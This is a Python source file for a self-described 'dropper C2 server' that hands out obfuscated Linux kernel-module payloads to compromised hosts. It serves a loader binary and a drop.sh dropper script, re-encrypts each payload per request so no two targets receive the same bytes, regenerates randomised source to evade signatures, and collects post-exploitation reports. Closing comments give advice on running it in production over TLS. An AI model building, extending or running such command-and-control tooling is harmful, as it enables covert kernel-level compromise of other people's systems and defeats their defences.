#!/usr/bin/env python3
"""Dropper C2 server — stdlib only, no deps.

Endpoints:
  POST /hello      — client info -> strategy (cached-blob | build-then-upload)
  GET  /blob/<k>   — XOR'd ko blob (16B key || payload) for kernel k (cache hit)
  POST /src        — obfuscated source tarball request (per-request random seed)
  POST /cache/<k>  — client uploads built .ko -> server XORs + caches it
  POST /report     — post-exploitation health report

Auth: X-Token header, compared constant-time against TOKEN env var.
Cache layout: ./cache/<kernel_ver>/orig.ko.enc  (+ meta.json)
Operator log: ./ops.log (+ optional WEBHOOK_URL env -> JSON POST)
"""
import base64
import hashlib
import hmac
import io
import json
import os
import random
import re
import secrets
import string
import subprocess
import sys
import tarfile
import time
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

TOKEN = os.environ.get("TOKEN", "")
PORT = int(os.environ.get("PORT", "8443"))
ROOT = os.path.dirname(os.path.abspath(__file__))
CACHE = os.path.join(ROOT, "cache")
SRC_REPO = os.environ.get("SRC_REPO", os.path.dirname(ROOT))
OBFUSCATOR = os.path.join(SRC_REPO, "obfuscator", "name_randomizer.py")
OPSLOG = os.path.join(ROOT, "ops.log")
WEBHOOK = os.environ.get("WEBHOOK_URL", "")

os.makedirs(CACHE, exist_ok=True)


def log_op(event, data):
    entry = {"ts": time.time(), "event": event, "data": data}
    line = json.dumps(entry, default=str)
    with open(OPSLOG, "a") as f:
        f.write(line + "\n")
    if WEBHOOK:
        try:
            req = urllib.request.Request(
                WEBHOOK, data=line.encode(),
                headers={"Content-Type": "application/json"})
            urllib.request.urlopen(req, timeout=5)
        except Exception:
            pass


def at_rest_cipher(data, key):
    enc = bytearray(data)
    for i in range(len(enc)):
        enc[i] ^= key[i % 32]
    return bytes(enc)


def get_at_rest_key():
    keyfile = os.path.join(ROOT, ".at_rest_key")
    if os.path.exists(keyfile):
        return bytes.fromhex(open(keyfile).read())
    key = secrets.token_bytes(32)
    with open(keyfile, "wb") as f:
        f.write(key.hex().encode())
    os.chmod(keyfile, 0o600)
    return key

def cache_dir(kver):
    safe = re.sub(r"[^A-Za-z0-9._+-]", "_", kver)
    return os.path.join(CACHE, safe)


def make_source_tar(seed):
    """Run the obfuscator with a fresh seed, tar the result into memory."""
    tmp = os.path.join(CACHE, f"src_{seed}")
    if os.path.exists(tmp):
        subprocess.run(["rm", "-rf", tmp], check=True)
    subprocess.run(
        [sys.executable, OBFUSCATOR,
         "--input", SRC_REPO, "--output", tmp, "--seed", str(seed)],
        check=True, capture_output=True)
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for root, _, files in os.walk(tmp):
            for f in files:
                p = os.path.join(root, f)
                tf.add(p, arcname=os.path.relpath(p, tmp))
    subprocess.run(["rm", "-rf", tmp], check=True)
    return buf.getvalue()


class Handler(BaseHTTPRequestHandler):
    def _auth(self):
        if not TOKEN:
            return True
        got = self.headers.get("X-Token", "")
        return hmac.compare_digest(got, TOKEN)

    def _send(self, code, body, ctype="application/json"):
        data = body if isinstance(body, bytes) else json.dumps(body).encode()
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _body(self):
        n = int(self.headers.get("Content-Length", 0))
        return self.rfile.read(n) if n else b""

    def log_message(self, *a):  # quiet
        pass

    def do_POST(self):
        if not self._auth():
            return self._send(403, {"err": "bad token"})
        p = self.path

        if p == "/hello":
            info = json.loads(self._body() or b"{}")
            kver = info.get("kernel", "")
            cd = cache_dir(kver)
            hit = os.path.exists(os.path.join(cd, "orig.ko.enc"))
            strategy = "cached-blob" if hit else "build-then-upload"
            log_op("hello", {"info": info, "strategy": strategy})
            return self._send(200, {"strategy": strategy, "kernel": kver})

        if p.startswith("/cache/"):
            kver = p.split("/", 2)[2]
            cd = cache_dir(kver)
            os.makedirs(cd, exist_ok=True)
            ko = self._body()
            # 4.4: orig.ko at-rest — encrypted with the server secret.
            # Plaintext never rests on disk; /blob re-ciphers fresh per
            # request from the encrypted copy.
            at_rest_key = get_at_rest_key()
            with open(os.path.join(cd, "orig.ko.enc"), "wb") as f:
                f.write(at_rest_cipher(ko, at_rest_key))
            # plaintext never written; legacy static blob removed
            blob_old = os.path.join(cd, "blob.bin")
            if os.path.exists(blob_old):
                os.unlink(blob_old)
            orig_old = os.path.join(cd, "orig.ko")
            if os.path.exists(orig_old):
                os.unlink(orig_old)
            with open(os.path.join(cd, "meta.json"), "w") as f:
                json.dump({"kernel": kver, "size": len(ko),
                           "sha256": hashlib.sha256(ko).hexdigest(),
                           "ts": time.time()}, f)
            log_op("cache-upload", {"kernel": kver, "size": len(ko)})
            return self._send(200, {"ok": True, "size": len(ko)})

        if p == "/src":
            seed = random.randint(10**6, 10**9)
            tar = make_source_tar(seed)
            log_op("src-request", {"seed": seed, "bytes": len(tar)})
            return self._send(200, tar, ctype="application/gzip")

        if p == "/report":
            rep = json.loads(self._body() or b"{}")
            log_op("report", rep)
            return self._send(200, {"ok": True})

        return self._send(404, {"err": "nope"})

    def do_GET(self):
        if not self._auth():
            return self._send(403, {"err": "bad token"})
        if self.path.startswith("/blob/"):
            kver = self.path.split("/", 2)[2]
            cd = cache_dir(kver)
            enc_path = os.path.join(cd, "orig.ko.enc")
            if not os.path.exists(enc_path):
                return self._send(404, {"err": "no cache for this kernel"})
            # 4.1: re-cipher per request — decrypt the at-rest copy with
            # the server secret, then cipher fresh ChaCha20 key+nonce via
            # the shared chacha_tool. Two targets with the same kernel
            # never receive the same bytes (polymorphic transport).
            try:
                keyfile = os.path.join(ROOT, ".at_rest_key")
                at_rest_key = bytes.fromhex(open(keyfile).read())
                enc = bytearray(open(enc_path, "rb").read())
                for i in range(len(enc)):
                    enc[i] ^= at_rest_key[i % 32]
                plain = bytes(enc)
                proc = subprocess.run(
                    [os.path.join(os.path.dirname(ROOT), "dist", "chacha_tool"), "enc"],
                    input=plain, capture_output=True, timeout=30)
                if proc.returncode != 0 or len(proc.stdout) < 44:
                    return self._send(500, {"err": "cipher failed"})
                log_op("blob-request", {"kernel": kver, "bytes": len(proc.stdout),
                                        "sha256": hashlib.sha256(proc.stdout).hexdigest()[:16]})
                return self._send(200, proc.stdout, ctype="application/octet-stream")
            except Exception as e:
                return self._send(500, {"err": str(e)})
        if self.path == "/src":
            seed = random.randint(10**6, 10**9)
            tar = make_source_tar(seed)
            log_op("src-request", {"seed": seed, "bytes": len(tar)})
            return self._send(200, tar, ctype="application/gzip")
        if self.path == "/loader.bin":
            p = os.path.join(os.path.dirname(ROOT), "dist", "loader")
            if not os.path.exists(p):
                return self._send(404, {"err": "loader not built"})
            with open(p, "rb") as f:
                return self._send(200, f.read(), ctype="application/octet-stream")
        if self.path == "/drop.sh":
            p = os.path.join(os.path.dirname(ROOT), "dropper", "drop.sh")
            if not os.path.exists(p):
                return self._send(404, {"err": "dropper not found"})
            with open(p, "rb") as f:
                return self._send(200, f.read(), ctype="text/plain")
        return self._send(404, {"err": "nope"})


if __name__ == "__main__":
    if not os.path.exists(OBFUSCATOR):
        print(f"[!] obfuscator not found: {OBFUSCATOR}")
        sys.exit(1)
    print(f"[*] dropper server on :{PORT} (token: {'set' if TOKEN else 'OFF'})")
    ThreadingHTTPServer(("0.0.0.0", PORT), Handler).serve_forever()

# 4.5 TLS note (production):
# The lab runs plain HTTP on localhost. For production, front this server
# with nginx TLS (Let's Encrypt or self-signed pinned cert) and require
# the X-Token header behind it. The dropper's req() already uses `curl -s -k`
# so it works unchanged against https://. Alternatively run the server
# itself with ssl.SSLContext wrapping ThreadingHTTPServer.socket.
